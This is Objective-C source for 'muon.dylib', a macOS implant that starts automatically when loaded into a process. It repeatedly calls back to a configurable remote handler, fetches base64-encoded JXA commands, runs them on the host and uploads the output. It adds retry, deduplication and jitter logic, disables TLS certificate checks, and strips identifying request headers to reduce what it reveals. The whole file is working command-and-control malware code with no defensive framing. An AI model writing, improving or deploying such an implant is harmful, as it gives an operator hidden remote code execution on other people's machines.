/*
 * muon.dylib is a minimal macOS agent that regularly checks in with a remote
 * server, receives JXA code, runs it on the host, and sends the results back.
 * 
 * It retries failed connections and undelivered results, avoids running the
 * same command twice, and reports when a command appears stuck.
 */
#import <Foundation/Foundation.h>
#import <OSAKit/OSAKit.h>
#include <stdarg.h>
#include <stdio.h>
#include <stdlib.h>
#include <time.h>

#define DEFAULT_IP @"127.0.0.1"
#define DEFAULT_PORT 1337
#define BASE_INTERVAL_S 10
#define MAX_BACKOFF_S 1800
#define IO_TIMEOUT_S 3
#define DEFAULT_EVAL_TIMEOUT_S 30.0
#define MAX_EVAL_TIMEOUT_S 3600.0
/*
 * Output is posted base64 encoded.
 */
#define MAX_OUTPUT_CHARS 760
// ~10 h of beacon cycles (one try per ~11-13s cycle) before dropping.
#define MAX_PENDING_TRIES 3000
// Bound the pending FIFO if /result stays unreachable.
#define MAX_PENDING_RESULTS 64
#define AGENT_VERSION @"1.0"

static NSURLSession *g_urlSession = nil;
static NSString *g_session = @"";
static volatile BOOL g_stop = NO;

/*
 * JXA executor:
 * One OSAScript per command, confined to one serial queue so commands never
 * execute concurrently. Each command runs in a fresh JXA context (no state
 * survives across commands).
 */
static dispatch_queue_t g_jsQueue = nil;
static OSALanguage *g_jsLanguage = nil;

/*
 * Shared agent state, guarded by g_stateLock (read and written by both the
 * watcher thread and the executor queue).
 */
static NSObject *g_stateLock = nil;
static NSString *g_lastCID = nil;                // Last executed command id.
static NSMutableArray *g_pendingResults = nil;   // Undelivered results, FIFO.
static NSUInteger g_pendingTries = 0;            // Consecutive failed flushes.
static BOOL g_evalRunning = NO;
static CFAbsoluteTime g_evalStart = 0;

/*
 * Upstream endpoint, parsed once at load from the environment into a global.
 */
static NSString *g_host = nil;
static NSInteger g_port = DEFAULT_PORT;
static double g_evalTimeout = DEFAULT_EVAL_TIMEOUT_S;

static void logmsg(NSString *format, ...) {
    va_list args;
    va_start(args, format);
    NSString *msg = [[NSString alloc] initWithFormat:format arguments:args];
    va_end(args);
    char ts[32];
    time_t t = time(NULL);
    struct tm tmv;
    localtime_r(&t, &tmv);
    strftime(ts, sizeof ts, "%Y-%m-%d %H:%M:%S", &tmv);
    fprintf(stderr, "[muon] %s %s\n", ts, [msg UTF8String]);
    fflush(stderr);
}

static NSString *envValue(NSString *name) {
    return [[[NSProcessInfo processInfo] environment][name]
        stringByTrimmingCharactersInSet:[NSCharacterSet whitespaceCharacterSet]];
}

static void configureUpstream(void) {
    g_host = envValue(@"HOST");
    if (g_host.length == 0) g_host = DEFAULT_IP;

    g_port = DEFAULT_PORT;
    NSString *p = envValue(@"PORT");
    if (p.length > 0) {
        NSCharacterSet *digits = [NSCharacterSet decimalDigitCharacterSet];
        BOOL numeric = [p rangeOfCharacterFromSet:[digits invertedSet]].location == NSNotFound;
        NSInteger v = [p integerValue];
        if (numeric && v >= 1 && v <= 65535) {
            g_port = v;
        } else {
            logmsg(@"invalid PORT '%@', using %d", p, DEFAULT_PORT);
        }
    }

    g_evalTimeout = DEFAULT_EVAL_TIMEOUT_S;
    NSString *e = envValue(@"EVAL_TIMEOUT_S");
    if (e.length > 0) {
        double v = [e doubleValue];
        if (v > 0) {
            g_evalTimeout = v < MAX_EVAL_TIMEOUT_S ? v : MAX_EVAL_TIMEOUT_S;
        } else {
            logmsg(@"invalid EVAL_TIMEOUT_S '%@', using %.0f", e, DEFAULT_EVAL_TIMEOUT_S);
        }
    }
}

static NSURL *httpsURL(NSString *path) {
    return [NSURL URLWithString:
        [NSString stringWithFormat:@"https://%@:%ld%@", g_host, (long)g_port, path]];
}

static NSURL *wssURL(void) {
    return [NSURL URLWithString:
        [NSString stringWithFormat:@"wss://%@:%ld/ws", g_host, (long)g_port]];
}

/*
 * Accept any server certificate:
 * Hand over the SecTrust without evaluating it. There is no authentication in
 * this (any server certificate is accepted).
 */
@interface TrustAllDelegate : NSObject <NSURLSessionDelegate>
@end
@implementation TrustAllDelegate
- (void)URLSession:(NSURLSession *)session
    didReceiveChallenge:(NSURLAuthenticationChallenge *)challenge
    completionHandler:(void (^)(NSURLSessionAuthChallengeDisposition, NSURLCredential *))completionHandler {
    if ([[challenge protectionSpace] authenticationMethod] == NSURLAuthenticationMethodServerTrust) {
        completionHandler(NSURLSessionAuthChallengeUseCredential,
                          [NSURLCredential credentialForTrust:[[challenge protectionSpace] serverTrust]]);
    } else {
        completionHandler(NSURLSessionAuthChallengePerformDefaultHandling, nil);
    }
}
@end

/*
 * Strictly minimal HTTP headers. CFNetwork injects User-Agent (host
 * process name + OS version), Accept, Accept-Language (locale) and
 * Accept-Encoding for any header the request does not carry. An explicit
 * empty value pre-empts the default, so the header leaves empty and leaks
 * nothing. The stack still manages Host, Content-Length and the mandatory
 * websocket handshake headers on its own. On websocket requests the
 * Connection header must stay untouched (RFC 6455 requires "Connection: Upgrade"
 * and the WS stack provides it.
 */
static void minimizeHeaders(NSMutableURLRequest *req, BOOL ws) {
    req.allHTTPHeaderFields = @{};
    [req setValue:@"" forHTTPHeaderField:@"User-Agent"];
    [req setValue:@"" forHTTPHeaderField:@"Accept"];
    [req setValue:@"" forHTTPHeaderField:@"Accept-Language"];
    [req setValue:@"" forHTTPHeaderField:@"Accept-Encoding"];
    [req setValue:@"" forHTTPHeaderField:@"Sec-WebSocket-Extensions"];
    if (!ws) {
        [req setValue:@"" forHTTPHeaderField:@"Connection"];
    }
}

static BOOL httpsPing(void) {
    NSURL *url = httpsURL(@"/ping");
    NSMutableURLRequest *req = [NSMutableURLRequest requestWithURL:url];
    req.timeoutInterval = IO_TIMEOUT_S;
    minimizeHeaders(req, NO);
    __block BOOL ok = NO;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    NSURLSessionDataTask *task = [g_urlSession dataTaskWithRequest:req
        completionHandler:^(NSData *data, NSURLResponse *resp, NSError *err) {
            (void)data;
            ok = (err == nil && [(NSHTTPURLResponse *)resp statusCode] == 200);
            dispatch_semaphore_signal(sem);
        }];
    [task resume];
    dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, (IO_TIMEOUT_S + 1) * NSEC_PER_SEC));
    return ok;
}

static BOOL wssPing(void) {
    NSMutableURLRequest *wsReq = [NSMutableURLRequest requestWithURL:wssURL()];
    minimizeHeaders(wsReq, YES);
    NSURLSessionWebSocketTask *task = [g_urlSession webSocketTaskWithRequest:wsReq];
    __block BOOL ok = NO;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    [task sendPingWithPongReceiveHandler:^(NSError *err) {
        ok = (err == nil);               // Fires when the server pong arrives.
        dispatch_semaphore_signal(sem);
    }];
    [task resume];
    dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, (IO_TIMEOUT_S + 1) * NSEC_PER_SEC));
    [task cancel];
    return ok;
}

/*
 * POST a JSON document over HTTPS. Returns the HTTP status (0 on transport
 * failure). respOut receives the decoded JSON body on 200.
 */
static NSInteger postJSON(NSString *path, NSDictionary *obj, NSDictionary **respOut) {
    NSURL *url = httpsURL(path);
    NSMutableURLRequest *req = [NSMutableURLRequest requestWithURL:url];
    req.HTTPMethod = @"POST";
    req.timeoutInterval = IO_TIMEOUT_S;
    minimizeHeaders(req, NO);
    // CFNetwork forces a Content-Type on POSTs with a body (it would inject
    // application/x-www-form-urlencoded). Set the accurate one instead.
    [req setValue:@"application/json" forHTTPHeaderField:@"Content-Type"];
    req.HTTPBody = [NSJSONSerialization dataWithJSONObject:obj options:0 error:nil];
    __block NSInteger status = 0;
    __block NSDictionary *resp = nil;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    NSURLSessionDataTask *task = [g_urlSession dataTaskWithRequest:req
        completionHandler:^(NSData *data, NSURLResponse *r, NSError *err) {
            if (err == nil && [r isKindOfClass:[NSHTTPURLResponse class]]) {
                status = [(NSHTTPURLResponse *)r statusCode];
                if (status == 200 && data.length > 0) {
                    resp = [NSJSONSerialization JSONObjectWithData:data options:0 error:nil];
                }
            }
            dispatch_semaphore_signal(sem);
        }];
    [task resume];
    dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, (IO_TIMEOUT_S + 1) * NSEC_PER_SEC));
    if (respOut) *respOut = resp;
    return status;
}

/*
 * Escape a command so it can be embedded as a JavaScript string literal.
 * Single pass over the unichars. Worst case every character expands to six
 * (\u2028 escapes), so the buffer is sized len*6 and filled linearly
 * (no intermediate string allocations).
 */
static NSString *jsEscape(NSString *s) {
    NSUInteger len = s.length;
    if (len == 0) return @"";
    unichar *out = malloc(((size_t)len * 6) * sizeof(unichar));
    if (!out) return s;
    NSUInteger o = 0;
    for (NSUInteger i = 0; i < len; i++) {
        unichar c = [s characterAtIndex:i];
        switch (c) {
            case '\\': out[o++] = '\\'; out[o++] = '\\'; break;
            case '"':  out[o++] = '\\'; out[o++] = '"';  break;
            case '\n': out[o++] = '\\'; out[o++] = 'n';  break;
            case '\r': out[o++] = '\\'; out[o++] = 'r';  break;
            case 0x2028:
            case 0x2029:              // Legal in JSON, illegal in JS literals.
                out[o++] = '\\'; out[o++] = 'u'; out[o++] = '2';
                out[o++] = '0';  out[o++] = '2';
                out[o++] = (c == 0x2028) ? '8' : '9';
                break;
            default: out[o++] = c;
        }
    }
    NSString *r = [NSString stringWithCharacters:out length:o];
    free(out);
    return r;
}

static NSString *const kErrMarker = @"\x01ERROR\x01";

/*
 * Wrap the server sent source so that:
 *     - console.log/info/warn/error output is captured into the result instead
 *       of leaking to the host process's stderr.
 *     - The completion value of the source is stringified in JS (richer than
 *       the Apple-event string coercion).
 *     - An exception becomes a string prefixed with kErrMarker, which the code
 *       below turns into ok=false.
 */
static NSString *wrapperSource(NSString *src) {
    return [NSString stringWithFormat:
        @"(function () {\n"
        @"  var __logs = [];\n"
        @"  var __cap = function () {\n"
        @"    try { __logs.push(Array.prototype.slice.call(arguments).map(String).join(' ')); } catch (e) {}\n"
        @"  };\n"
        @"  console.log = __cap; console.info = __cap; console.warn = __cap; console.error = __cap;\n"
        @"  var __r, __out;\n"
        @"  try {\n"
        @"    __r = eval(\"%@\");\n"
        @"    __out = (__r === undefined) ? 'undefined' : String(__r);\n"
        @"  } catch (e) {\n"
        @"    __out = '%@' + String(e && e.message ? e.message : e);\n"
        @"  }\n"
        @"  if (__logs.length > 0) __out += '\\n' + __logs.join('\\n');\n"
        @"  return __out;\n"
        @"})();", jsEscape(src), kErrMarker];
}

/*
 * Deliver a result to the handler. Any failure keeps the result pending for
 * the next beacon's flush. A 404 can be transient (the handler restarted
 * between our beacon and this POST. The session id is derived, so it will
 * exist again after our next beacon registers it). Rid dedup on the handler
 *  makes an accidental double delivery harmless.
 */
static void postResult(NSDictionary *result) {
    NSInteger status = postJSON(@"/result", result, NULL);
    if (status == 200) {
        logmsg(@"result delivered");
    } else {
        logmsg(@"result POST failed (status %ld); will retry", (long)status);
        @synchronized (g_stateLock) {
            [g_pendingResults addObject:result];
            if (g_pendingResults.count > MAX_PENDING_RESULTS) {
                // Bound memory (oldest dropped).
                [g_pendingResults removeObjectAtIndex:0];
            }
        }
    }
}

/*
 * Execute server JXA in a fresh OSAScript and report the outcome to /result.
 * Runs on g_jsQueue (serial), so commands queue up behind each other instead
 * of racing the component. A blocking command that wedges past EVAL_TIMEOUT_S
 * leaves the thread wedged (OSAScript cannot be interrupted). The agent
 * reports busy and refuses further commands. The result upload runs OFF the
 * executor queue, so a slow POST never delays the next command.
 */
static void evaluateJXA(NSString *session, NSString *cid,
                        NSString *srcB64, NSString *src) {
    dispatch_async(g_jsQueue, ^{
        @autoreleasepool {   // GCD threads get no per-block pool of their own.
        @synchronized (g_stateLock) {
            g_evalRunning = YES;
            g_evalStart = CFAbsoluteTimeGetCurrent();
        }
        if (!g_jsLanguage) {
            g_jsLanguage = [OSALanguage languageForName:@"JavaScript"];
            if (!g_jsLanguage) {
                logmsg(@"OSA JavaScript language unavailable");
                NSDictionary *result = @{
                    @"session": session,
                    @"rid": [[NSUUID UUID] UUIDString],
                    @"cid": cid,
                    @"ok": @NO,
                    @"output": [[@"OSA JavaScript language unavailable"
                                 dataUsingEncoding:NSUTF8StringEncoding]
                               base64EncodedStringWithOptions:0],
                    @"cmd": srcB64.length > 256 ? [srcB64 substringToIndex:256] : srcB64,
                };
                @synchronized (g_stateLock) { g_evalRunning = NO; }
                postResult(result);
                return;
            }
            logmsg(@"JXA executor ready (OSA JavaScript component)");
        }
        NSDictionary *err = nil;
        OSAScript *script = [[OSAScript alloc] initWithSource:wrapperSource(src)
                                                     language:g_jsLanguage];
        NSAppleEventDescriptor *desc = [script executeAndReturnError:&err];
        BOOL ok = (err == nil);
        NSString *out;
        if (err) {
            out = err[OSAScriptErrorMessageKey]
                  ?: err[NSLocalizedDescriptionKey]
                  ?: @"script error";
        } else {
            out = [desc stringValue] ?: @"undefined";
            if ([out hasPrefix:kErrMarker]) {
                ok = NO;
                out = [out substringFromIndex:kErrMarker.length];
            }
        }
        if (out.length > MAX_OUTPUT_CHARS) {
            out = [out substringToIndex:MAX_OUTPUT_CHARS];
        }
        // The output goes to the handler base64 encoded. The handler stores
        // and displays it raw (decoding is the operator's job).
        NSString *outB64 = [[out dataUsingEncoding:NSUTF8StringEncoding]
            base64EncodedStringWithOptions:0];
        NSDictionary *result = @{
            @"session": session,
            @"rid": [[NSUUID UUID] UUIDString],
            @"cid": cid,
            @"ok": @(ok),
            @"output": outB64,
            @"cmd": srcB64.length > 256 ? [srcB64 substringToIndex:256] : srcB64,
        };
        logmsg(@"jxa ok=%@ -> %@", @(ok), out);
        @synchronized (g_stateLock) { g_evalRunning = NO; }
        // Upload off the executor queue. The next command can start while this
        // result is still in flight.
        dispatch_async(dispatch_get_global_queue(DISPATCH_QUEUE_PRIORITY_DEFAULT, 0), ^{
            @autoreleasepool {
                postResult(result);
            }
        });
        }                                                    // autoreleasepool
    });
}

/*
 * Redeliver a result whose POST failed. Called from the watcher thread after
 * each successful beacon registration, so a transient handler outage only
 * delays output (it is dropped after MAX_PENDING_TRIES tries). Even a handler
 * restart is survivable, because the handler derives the session id from
 * host+pid.
 */
static void flushPendingResult(void) {
    NSDictionary *pending;
    NSUInteger tries;
    @synchronized (g_stateLock) {
        pending = g_pendingResults.firstObject;
        tries = g_pendingTries;
    }
    if (!pending) return;
    NSInteger status = postJSON(@"/result", pending, NULL);
    if (status == 200) {
        logmsg(@"pending result delivered");
        @synchronized (g_stateLock) {
            if (g_pendingResults.count > 0) [g_pendingResults removeObjectAtIndex:0];
            g_pendingTries = 0;
        }
        return;
    }
    tries++;
    @synchronized (g_stateLock) { g_pendingTries = tries; }
    if (tries >= MAX_PENDING_TRIES) {
        logmsg(@"pending result undeliverable after %lu tries; dropping it",
               (unsigned long)tries);
        @synchronized (g_stateLock) {
            if (g_pendingResults.count > 0) [g_pendingResults removeObjectAtIndex:0];
            g_pendingTries = 0;
        }
    } else {
        logmsg(@"pending result still undeliverable (status %ld, try %lu)",
               (long)status, (unsigned long)tries);
    }
}

/*
 * Connect back to the handler over HTTPS:
 * Register (refresh) the session and pick up a queued command, which is handed
 * to the JXA executor queue so it never blocks the watcher loop.
 *
 * Commands carry a cid:
 * A redelivered cid is never executed twice (only its result is retried).
 */
static void beacon(void) {
    BOOL busy = NO;
    @synchronized (g_stateLock) {
        busy = g_evalRunning
               && CFAbsoluteTimeGetCurrent() - g_evalStart > g_evalTimeout;
    }

    NSString *host = [[NSProcessInfo processInfo] hostName];
    if (host.length == 0) host = @"unknown";
    NSDictionary *resp = nil;
    postJSON(@"/beacon",
             @{@"host": host,
               @"pid": @([[NSProcessInfo processInfo] processIdentifier]),
               @"ver": AGENT_VERSION,
               @"busy": @(busy)},
             &resp);
    if (!resp) {
        logmsg(@"beacon FAILED on %@:%ld", g_host, (long)g_port);
        return;
    }
    g_session = [resp[@"session"] isKindOfClass:[NSString class]] ? resp[@"session"] : @"";
    // Re-registered (possibly on a restarted handler, the session id is
    // derived from host+pid, so it is the same id). Now is the moment to retry
    // a result that could not be delivered earlier, while the session is
    // guaranteed to exist on the handler.
    flushPendingResult();
    id verObj = resp[@"ver"];
    if (![verObj isKindOfClass:[NSString class]] || ![verObj isEqualToString:AGENT_VERSION]) {
        logmsg(@"handler version mismatch: agent %@, handler %@",
               AGENT_VERSION, [verObj description]);
    }
    NSDictionary *cmdObj = [resp[@"cmd"] isKindOfClass:[NSDictionary class]] ? resp[@"cmd"] : nil;
    NSString *cid = [cmdObj[@"id"] isKindOfClass:[NSString class]] ? cmdObj[@"id"] : nil;
    if (cid.length == 0) return;

    // The handler sends base64 encoded source (src_b64) so that no layer can
    // mangle quoting, newlines or unicode. It is mandatory. A command without
    // a decodable src_b64 is never executed. It is acked with an error result
    // (via postResult, so the ack itself is retried) to clear the in-flight
    // command instead of redelivering it forever.
    NSString *srcB64 = [cmdObj[@"src_b64"] isKindOfClass:[NSString class]] ? cmdObj[@"src_b64"] : nil;
    NSString *src = nil;
    if (srcB64.length > 0) {
        NSData *decoded = [[NSData alloc] initWithBase64EncodedString:srcB64 options:0];
        src = decoded ? [[NSString alloc] initWithData:decoded
                                              encoding:NSUTF8StringEncoding] : nil;
    }
    if (src.length == 0) {
        logmsg(@"cmd %@ has missing or undecodable src_b64; acking with an error", cid);
        postResult(@{@"session": [g_session copy],
                     @"rid": [[NSUUID UUID] UUIDString],
                     @"cid": cid,
                     @"ok": @NO,
                     @"output": [[@"missing or invalid base64 command"
                                  dataUsingEncoding:NSUTF8StringEncoding]
                                 base64EncodedStringWithOptions:0],
                     @"cmd": srcB64.length > 256 ? [srcB64 substringToIndex:256]
                                                : (srcB64.length > 0 ? srcB64 : @"<missing>")});
        return;
    }

    @synchronized (g_stateLock) {
        if ([cid isEqualToString:g_lastCID]) {
            return;   // Redelivery: already executed, result retry handles it.
        }
        if (g_evalRunning) {
            logmsg(@"executor busy; leaving cmd %@ in flight", cid);
            return;
        }
        g_lastCID = [cid copy];
    }
    logmsg(@"dispatching jxa (%lu bytes, cmd %@) to the executor queue",
           (unsigned long)src.length, cid);
    evaluateJXA([g_session copy], cid, srcB64, src);
}

static void watcherLoop(void) {
    long fails = 0;
    logmsg(@"watcher started, pinging https+wss://%@:%ld (no auth, cert not validated)",
           g_host, (long)g_port);
    while (!g_stop) {
        @autoreleasepool {// Drain per-cycle temporaries on the watcher thread.
        BOOL ok = httpsPing() && wssPing();
        if (ok) {
            fails = 0;
            // 10s + 1-3s jitter.
            unsigned int wait = BASE_INTERVAL_S + 1 + arc4random_uniform(3);
            logmsg(@"ping OK (https+wss) on %@:%ld, next in %us", g_host, (long)g_port, wait);
            beacon();
            sleep(wait);
        } else {
            fails++;
            long wait = BASE_INTERVAL_S * fails;
            if (wait > MAX_BACKOFF_S) wait = MAX_BACKOFF_S;
            logmsg(@"ping FAILED on %@:%ld (attempt %ld), next in %lds",
                   g_host, (long)g_port, fails, wait);
            sleep((unsigned int)wait);
        }
        }                                                    // autoreleasepool
    }
}

__attribute__((constructor)) static void run(void) {
    configureUpstream();                // Parse HOST/PORT/EVAL_TIMEOUT_S once.
    g_stateLock = [NSObject new];
    g_pendingResults = [NSMutableArray new];
    g_jsQueue = dispatch_queue_create("js.evaluator", DISPATCH_QUEUE_SERIAL);
    NSURLSessionConfiguration *cfg = [NSURLSessionConfiguration ephemeralSessionConfiguration];
    cfg.timeoutIntervalForRequest = IO_TIMEOUT_S;
    cfg.timeoutIntervalForResource = IO_TIMEOUT_S + 1;
    g_urlSession = [NSURLSession sessionWithConfiguration:cfg
                                                delegate:[[TrustAllDelegate alloc] init]
                                           delegateQueue:nil];
    logmsg(@"TLS ready via NSURLSession (server certificate validation disabled)");
    dispatch_async(dispatch_get_global_queue(DISPATCH_QUEUE_PRIORITY_BACKGROUND, 0), ^{
        watcherLoop();
    });
}

__attribute__((destructor)) static void stop(void) {
    g_stop = YES;
    [g_urlSession invalidateAndCancel];
    g_urlSession = nil;
}
